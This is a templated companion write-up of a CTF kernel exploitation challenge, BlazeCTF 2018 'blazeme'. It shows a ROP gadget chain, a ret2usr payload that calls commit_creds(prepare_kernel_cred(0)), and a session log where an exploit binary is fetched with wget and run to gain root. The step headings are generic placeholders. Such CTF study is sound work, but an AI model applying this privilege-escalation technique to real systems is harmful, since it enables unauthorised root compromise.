# Blazeme

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DBCCB572CE1F5A79`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/blazectf-2018/blazeme-420/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/blazeme-420/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for Blazeme.

## Concept

Reproduce the documented solution for Blazeme and recover the flag.

## Objective

Reproduce the documented solution for Blazeme and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

wget

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Kernel exploitation challenge!

ssh blazeme@{target_ip} password: <REDACTED_SECRET>

Download here (6 MB)

The flag in this archive is not the real flag. It's there to make you feel good when your exploit works locally.

Author: crixer

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
#define KBUF_LEN (64)
// ...
if (count > KBUF_LEN) {
    printk(KERN_INFO "blazeme_wrtie invaild paramter count (%zu)\n", count);
    ret = ERR_BLAZEME_OK;
    goto out;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
0xffffffff810e14d6 mov ecx, 0x10 ; mov rax, rcx ; ret
0xffffffff8127b8f9 mov eax, 0x7fffffff ; pop rbp ; ret
0x1234123412341234 popped rbp value for previous gadget
0xffffffff81102330 shl rax, cl ; ret
0xFFFFFFFF8107BC1D call rax

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
struct trap_frame64 {
    void*     rip;
    uint64_t  cs;
    uint64_t  rflags;
    void*     rsp;
    uint64_t  ss;
} __attribute__ (( packed )) tf;

void  prepare_tf(void) {
    asm(
        "xor %eax, %eax;"
        "mov %cs, %ax;"
        "pushq %rax;   popq tf+8;"
        "pushfq;      popq tf+16;"
        "pushq %rsp; popq tf+24;"
        "mov %ss, %ax;"
        "pushq %rax;   popq tf+32;"
    );
    tf.rip = &shell;
    tf.rsp  -= 1024;   //  unused  part of  stack
}

void payload() {
   commit_creds(prepare_kernel_cred(0)); // we get these functions' addresses from kallsyms.
   asm("movq $tf, %rsp; swapgs; iretq;");
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
ssh blazeme@{target_ip}
blazeme@{target_ip}'s password:
<REDACTED_SECRET> to Ubuntu 16.04.4 LTS (GNU/Linux 4.4.0-1054-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  Get cloud support with Ubuntu Advantage Cloud Guest:
    http://www.ubuntu.com/business/services/cloud

1 package can be updated.
0 updates are security updates.

*** System restart required ***
Last login: Tue Apr 24 09:56:16 2018 from {target_ip}
WARNING: Image format was not specified for '/tmp/tmp.SdKt0lWWkV' and probing guessed raw.
         Automatically detecting the format is dangerous for raw images, write operations on block 0 will be restricted.
         Specify the 'raw' format explicitly to remove the restrictions.
warning: TCG doesn't support requested feature: CPUID.01H:ECX.vmx [bit 5]
Welcome to Buildroot
buildroot login: blazeme
Password:
<REDACTED_SECRET> can't change directory to '/home/blazeme'
cd /tmp
wget {target_ip}/a.out
Connecting to {target_ip} ({target_ip}:80)
a.out                100% |*******************************|   825k  0:00:00 ETA
chmod +x a.out
./a.out
cs=0x33 ss=0x2b rip=0x4009ae rsp=0x7fffd223f0a0 rflags=0x246
shellcode at 0x7fffffff0000 jumping to 0x400a17
Segmentation fault
./a.out
cs=0x33 ss=0x2b rip=0x4009ae rsp=0x7ffeef33fae0 rflags=0x246
ashellcode at 0x7fffffff0000 jumping to 0x400a17
HACKED!!!!!!
ls
a.out        messages     messages.0   resolv.conf
cd /
ls
bin         lib         media       root        tmp
dev         lib64       mnt         run         usr
etc         linuxrc     opt         sbin        var
flag        lost+found  proc        sys
cat flag
<REDACTED_FLAG>}}}
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/blazectf-2018/blazeme-420/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/blazeme-420/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
